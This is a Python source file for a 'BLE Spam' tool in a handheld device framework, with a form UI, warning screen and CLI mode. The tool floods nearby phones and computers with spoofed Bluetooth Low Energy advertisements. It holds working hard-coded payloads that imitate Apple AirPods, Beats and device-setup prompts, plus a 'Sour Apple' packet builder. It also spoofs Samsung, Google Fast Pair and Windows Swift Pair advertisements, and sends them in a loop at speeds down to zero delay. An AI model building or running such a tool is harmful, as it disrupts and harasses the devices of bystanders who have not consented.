from __future__ import annotations

import os
import random
import threading
import time
from typing import Any, Callable


from flint.core.dependency import Dependency
from flint.core.i18n import N_, tr
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.ui.primitives import HEADER_H, draw_badge
from flint.ui.theme import Theme
from pixie.keys import KEY1
from pixie.layout import text_row_height
from pixie.screens.form_screen_base import FormRow, FormScreenBase
from pixie.screens.param_screen import ParamDef
from pixie.screens.warning_screen import WarningScreen
from pixie.tokens import SPACE
from pixie.widgets import RadarPulse

MODES = ["Apple", "Samsung", "Google", "Windows", "ALL"]
SPEEDS = [150, 80, 30, 10, 0]
SPEED_LABELS = ["Slow", "Med", "Fast", "Vfast", "Max"]

APPLE_PAYLOADS: list[tuple[str, bytes]] = [
    ("AirPods",           bytes([0x4C,0x00,0x07,0x19,0x07,0x02,0x55]) + bytes(22)),
    ("AirPods Pro",       bytes([0x4C,0x00,0x07,0x19,0x07,0x0E,0x55]) + bytes(22)),
    ("AirPods Max",       bytes([0x4C,0x00,0x07,0x19,0x07,0x0A,0x55]) + bytes(22)),
    ("AirPods Gen 2",     bytes([0x4C,0x00,0x07,0x19,0x07,0x0F,0x55]) + bytes(22)),
    ("AirPods Gen 3",     bytes([0x4C,0x00,0x07,0x19,0x07,0x13,0x55]) + bytes(22)),
    ("AirPods Pro Gen 2", bytes([0x4C,0x00,0x07,0x19,0x07,0x14,0x55]) + bytes(22)),
    ("Beats Solo Pro",    bytes([0x4C,0x00,0x07,0x19,0x07,0x0C,0x55]) + bytes(22)),
    ("Beats Studio Buds", bytes([0x4C,0x00,0x07,0x19,0x07,0x11,0x55]) + bytes(22)),
    ("Beats Fit Pro",     bytes([0x4C,0x00,0x07,0x19,0x07,0x12,0x55]) + bytes(22)),
    ("Beats Buds+",       bytes([0x4C,0x00,0x07,0x19,0x07,0x16,0x55]) + bytes(22)),
    ("AppleTV Setup",     bytes([0x4C,0x00,0x04,0x04,0x2A,0x00,0x00]) + bytes(22)),
    ("Setup New Phone",   bytes([0x4C,0x00,0x04,0x04,0x2A,0x01,0x00]) + bytes(22)),
    ("Apple Watch",       bytes([0x4C,0x00,0x07,0x19,0x07,0x0B,0x55]) + bytes(22)),
    ("iPad",              bytes([0x4C,0x00,0x04,0x04,0x2A,0x02,0x00]) + bytes(22)),
    ("iPhone",            bytes([0x4C,0x00,0x04,0x04,0x2A,0x03,0x00]) + bytes(22)),
    ("MacBook",           bytes([0x4C,0x00,0x04,0x04,0x2A,0x04,0x00]) + bytes(22)),
    ("HomePod",           bytes([0x4C,0x00,0x07,0x19,0x07,0x09,0x55]) + bytes(22)),
    ("BeatsX",            bytes([0x4C,0x00,0x07,0x19,0x07,0x05,0x55]) + bytes(22)),
    ("Beats Pill+",       bytes([0x4C,0x00,0x07,0x19,0x07,0x08,0x55]) + bytes(22)),
    ("Powerbeats3",       bytes([0x4C,0x00,0x07,0x19,0x07,0x06,0x55]) + bytes(22)),
    ("Powerbeats Pro",    bytes([0x4C,0x00,0x07,0x19,0x07,0x0B,0x55]) + bytes(22)),
    ("Beats Studio3",     bytes([0x4C,0x00,0x07,0x19,0x07,0x07,0x55]) + bytes(22)),
]

SOUR_APPLE_TYPES = [0x27, 0x09, 0x02, 0x1E, 0x2B, 0x2D, 0x2F, 0x01, 0x06, 0x20, 0xC0]

FASTPAIR_MODELS = [
    b"\x2C\x01\x00",
    b"\xDA\x2B\x00",
    b"\x8B\x66\x00",
    b"\x06\xB7\x00",
    b"\x72\xEF\x00",
    b"\x30\x56\x00",
    b"\xF5\x25\x00",
    b"\xE4\x2D\x00",
    b"\x39\x48\x00",
    b"\x51\x30\x00",
    b"\xC9\x9D\x00",
    b"\x0A\xAB\x00",
    b"\xED\x73\x00",
    b"\x09\x64\x00",
    b"\xCB\x01\x00",
]

SAMSUNG_MODELS = [
    0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08,
    0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13, 0x14, 0x15,
    0x16, 0x17, 0x18, 0x1B, 0x1C, 0x1D, 0x1E, 0x20,
]

SWIFTPAIR_NAMES = [
    "Speaker", "Keyboard", "Mouse", "Headset", "Earbuds",
    "Gamepad", "FBI Van", "NSA Mic", "AirPods", "Buds Pro",
    "Free BT", "HACK", "Skynet", "HAL9000",
]


def _build_sour_apple() -> bytes:
    sub = random.choice(SOUR_APPLE_TYPES)
    pkt = bytearray([0x10, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC1, sub])
    pkt += os.urandom(3)
    pkt += bytes([0x00, 0x00, 0x10])
    pkt += os.urandom(3)
    return bytes(pkt)


def _build_fastpair(model_bytes: bytes) -> bytes:
    return bytes([
        0x02, 0x01, 0x06,
        0x06, 0x16,
        0x2C, 0xFE,
    ]) + model_bytes


def _build_samsung(model: int) -> bytes:
    return bytes([
        0x0E, 0xFF,
        0x75, 0x00,
        0x01, 0x00, 0x02, 0x00,
        0x01, 0x01, 0xFF, 0x00,
        0x00, 0x43,
        model,
    ])


def _build_swiftpair(name: str) -> bytes:
    name_b = name.encode("utf-8")[:10]
    vendor = bytes([0x06, 0x00, 0x03, 0x00, 0x80])
    adv = bytearray([0x02, 0x01, 0x06])
    adv += bytes([len(vendor) + 1, 0xFF]) + vendor
    adv += bytes([len(name_b) + 1, 0x08]) + name_b
    return bytes(adv[:31])


def _build_apple_adv(name: str, data: bytes) -> bytes:
    full = bytearray(31)
    full[0] = len(data) + 1
    full[1] = 0xFF
    full[2:2 + len(data)] = data
    return bytes(full)


_MODE_TARGETS = {
    "Apple":   "iOS, macOS, Beats",
    "Samsung": "Galaxy Buds, Watches",
    "Google":  "Android Fast Pair devices",
    "Windows": "Swift Pair devices",
    "ALL":     "multi-platform",
}

# Phase speed (cycles/sec) of the "on-air" radar pulse while transmitting —
# a fast, fixed cadence (not tied to packet speed) so the animation reads as
# "device is transmitting" rather than as a progress bar.
_PULSE_HZ = 0.9

# Row 0's y — mirrors FormScreenBase's own content_top (HEADER_H + one pad
# unit). AppShell draws the global status bar *after* the tool renders
# (pixie/app_shell.py), painting over y < theme.status_bar_h (18px) — so
# anything drawn inside draw_tool_header's own HEADER_H strip (y 0..24, see
# pixie/primitives.py) is partly or fully clipped. The status/pulse
# indicator below lives in the scrollable content area instead
# (y >= HEADER_H), never in the header.
_STATUS_ROW_Y = HEADER_H + SPACE[1]


@flint_tool
class BleSpamTool(FormScreenBase):
    id = "ble_spam"
    name = N_("BLE Spam")
    category = N_("Bluetooth")
    icon = None
    help_text = N_("""\
Floods nearby devices with Bluetooth Low Energy advertisement packets.

# Controls
OK / 4  Start / stop spam
◄ ►     Change setting
▲▼      Navigate rows
ESC     Exit
""")
    dependencies = [Dependency(name="hcitool", required=True)]

    cli_params: list[ParamDef] = [
        ParamDef(key="mode", label=tr("Mode"), type="enum", default=MODES[0], choices=list(MODES)),
        ParamDef(key="speed", label=tr("Speed"), type="enum",
                  default=SPEED_LABELS[2], choices=list(SPEED_LABELS)),
    ]

    def __init__(self) -> None:
        rows = [
            # Value left blank — the ACTIVE/IDLE badge is painted over this
            # row by _draw_status_overlay() instead of plain text, since it
            # needs color and (while running) the live radar pulse.
            FormRow("status",  tr("STATUS"),  "readonly", ""),
            FormRow("mode",    tr("MODE"),    "enum",     MODES[0],
                     choices=list(MODES)),
            FormRow("speed",   tr("SPEED"),   "enum",     SPEED_LABELS[2],
                     choices=list(SPEED_LABELS)),
            FormRow("target",  tr("TARGETS"), "readonly", _MODE_TARGETS.get(MODES[0], "")),
            FormRow("packets", tr("PACKETS"), "readonly", "0"),
            FormRow("last",    tr("LAST"),    "readonly", "--"),
        ]
        super().__init__(tr("BLE SPAM"), rows, button_label=None)
        self._index = 1  # default focus on MODE — STATUS (row 0) is read-only display
        self._running = False
        self._lock = threading.Lock()
        self._thread: threading.Thread | None = None
        self._ctx: Any = None
        self._warning = WarningScreen()

    # --- compat properties (tests + CLI access these directly) ---------------

    @property
    def _mode_idx(self) -> int:
        mode = self.values.get("mode", MODES[0])
        try:
            return MODES.index(mode)
        except ValueError:
            return 0

    @_mode_idx.setter
    def _mode_idx(self, v: int) -> None:
        self._set_mode(MODES[v % len(MODES)])

    @property
    def _speed_idx(self) -> int:
        speed = self.values.get("speed", SPEED_LABELS[2])
        try:
            return SPEED_LABELS.index(speed)
        except ValueError:
            return 2

    @_speed_idx.setter
    def _speed_idx(self, v: int) -> None:
        self.set_value("speed", SPEED_LABELS[v % len(SPEED_LABELS)])

    @property
    def _packets(self) -> int:
        return int(self.values.get("packets", "0"))

    @_packets.setter
    def _packets(self, v: int) -> None:
        self.set_value("packets", str(v))

    @property
    def _last_device(self) -> str:
        return str(self.values.get("last", ""))

    @_last_device.setter
    def _last_device(self, v: str) -> None:
        self.set_value("last", v)

    def _set_mode(self, mode: str) -> None:
        self.set_value("mode", mode)
        self.set_value("target", _MODE_TARGETS.get(mode, ""))

    # --- tool contract ---------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._warning = WarningScreen()

    def deinit(self, ctx: Any) -> None:
        self._running = False
        self._ctx = None
        if self._thread is not None:
            self._thread.join(timeout=0.3)
            self._thread = None

    def on_key(self, ctx: Any, key: str) -> str | tuple | None:  # type: ignore[override]
        if not self._warning.acknowledged:
            return self._warning.on_key(key)

        # Slot 1 (key 4) mirrors OK (ADR-0022): start/stop from any field.
        if key in ("OK", KEY1):
            self._toggle_spam()
            return None

        prev_mode = self.values.get("mode")
        result = super().on_key(key)
        if self.values.get("mode") != prev_mode:
            self.set_value("target", _MODE_TARGETS.get(self.values["mode"], ""))
        return result

    def _action_labels(self) -> list[str] | None:
        return [tr("Stop") if self._running else tr("Start")]   # key 4

    def render(self, c: ScaledDraw, img, theme: Any = None) -> None:
        _t = theme or Theme()
        if not self._warning.acknowledged:
            self._warning.render(c, img, _t)
            return

        super().render(c, img, _t)
        self._draw_status_overlay(c, img, _t)

    # --- content-area overlays ----------------------------------------------
    #
    # Deliberately NOT drawn in the tool header: AppShell paints the global
    # status bar on top of whatever the tool renders (pixie/app_shell.py), so
    # anything placed inside draw_tool_header's strip (y < HEADER_H) is
    # partly or fully clipped by it — this previously hid the ACTIVE/IDLE
    # badge entirely. See _STATUS_ROW_Y above.

    def _draw_status_overlay(self, c: ScaledDraw, img, _t: Theme) -> None:
        active = self._running
        label = tr("ACTIVE") if active else tr("IDLE")
        variant = "success" if active else "muted"
        # draw_badge defaults to font_size_xs internally — measure with the
        # same font instead of a flat "6px per char" guess (ADR-0020).
        badge_w = int(_default_font(_t.font_size_xs).getlength(label)) + 8
        # Derived from the theme's own row font (ADR-0020), not a hand-picked
        # literal — mirrors FormScreenBase's own row-height formula.
        badge_h = text_row_height(_t.font_size_sm) - 4
        w = img.width
        y0 = _STATUS_ROW_Y + 2
        x1 = w - 4
        x0 = x1 - badge_w
        # draw= is required: without it draw_badge draws straight onto the
        # physical canvas in logical coordinates, which only looks right at
        # scale=1 — under the emulator's HiDPI scale (flint/config.py,
        # EMULATOR_SCALE=2) it lands at the wrong position/size. Several
        # other tools' header badges have this same gap (see conversation);
        # ble_spam's own content-area badge must not repeat it.
        draw_badge(img, (x0, y0, x1, y0 + badge_h), label, draw=c, variant=variant)

        if active:
            # Live "on-air" radar animation beside the badge — feedback that
            # the radio is actively transmitting, distinct from the static
            # ACTIVE text (rich-visuals requirement: show what the device is
            # doing right now, not a frozen label).
            size = badge_h
            px1 = x0 - 6
            px0 = px1 - size
            phase = (time.monotonic() * _PULSE_HZ) % 1.0
            RadarPulse(phase=phase, color=_t.accent, bg=_t.bg).render(
                c, img, (px0, y0, size, size)
            )

    # --- spam lifecycle ----------------------------------------------------

    def _start_spam(self) -> None:
        self._running = True
        self.set_value("packets", "0")
        self.set_value("last", "--")
        self._thread = threading.Thread(target=self._worker, daemon=True)
        self._thread.start()

    def _toggle_spam(self) -> None:
        if self._running:
            self._running = False
        else:
            self._start_spam()

    def _worker(self) -> None:
        while self._running:
            try:
                mode_idx = self._mode_idx
                speed_idx = self._speed_idx
                adv, label, connectable = self._pick_payload(mode_idx)
                if self._ctx is not None:
                    self._ctx.hal.bt_ble_adv_once(adv, connectable)
                with self._lock:
                    self._packets = self._packets + 1
                    self._last_device = label
                delay = SPEEDS[speed_idx] / 1000.0
                if delay > 0:
                    time.sleep(delay)
            except Exception:
                with self._lock:
                    self._last_device = tr("ERROR")
                if self._running:
                    time.sleep(0.5)

    def _pick_payload(self, mode_idx: int) -> tuple[bytes, str, bool]:
        mode = MODES[mode_idx]
        if mode == "Apple" or mode == "ALL":
            sub_mode = random.randint(0, 1)
            if sub_mode == 0 and (mode == "Apple" or (mode == "ALL" and random.random() < 0.7)):
                name, data = random.choice(APPLE_PAYLOADS)
                return _build_apple_adv(name, data), name, False

        if mode == "Apple" or (mode == "ALL" and random.random() < 0.5):
            return _build_sour_apple(), "SourApple", False

        if mode == "Samsung" or (mode == "ALL" and random.random() < 0.33):
            model = random.choice(SAMSUNG_MODELS)
            return _build_samsung(model), f"Samsung {model:02X}", False

        if mode == "Google" or (mode == "ALL" and random.random() < 0.5):
            model_bytes = random.choice(FASTPAIR_MODELS)
            return _build_fastpair(model_bytes), "FastPair", False

        name = random.choice(SWIFTPAIR_NAMES)
        return _build_swiftpair(name), name, True

    # --- CLI support (Track 2) ------------------------------------------------

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._running:
            emit({"type": "line", "text": "ble spam is already running"})
            return

        self._ctx = ctx
        mode = str(args.get("mode", MODES[0]))
        speed = str(args.get("speed", SPEED_LABELS[2]))
        self._set_mode(mode if mode in MODES else MODES[0])
        self.set_value("speed", speed if speed in SPEED_LABELS else SPEED_LABELS[2])

        self._start_spam()
        emit({"type": "line",
              "text": f"ble spam started: mode={self.values['mode']} "
                      f"speed={self.values['speed']}"})

        while self._running and not should_stop():
            time.sleep(0.5)

        self._running = False
        if self._thread is not None:
            self._thread.join(timeout=0.3)
            self._thread = None

        packets = self._packets
        last_device = self._last_device
        emit({"type": "result", "data": {"packets": packets, "last_device": last_device}})
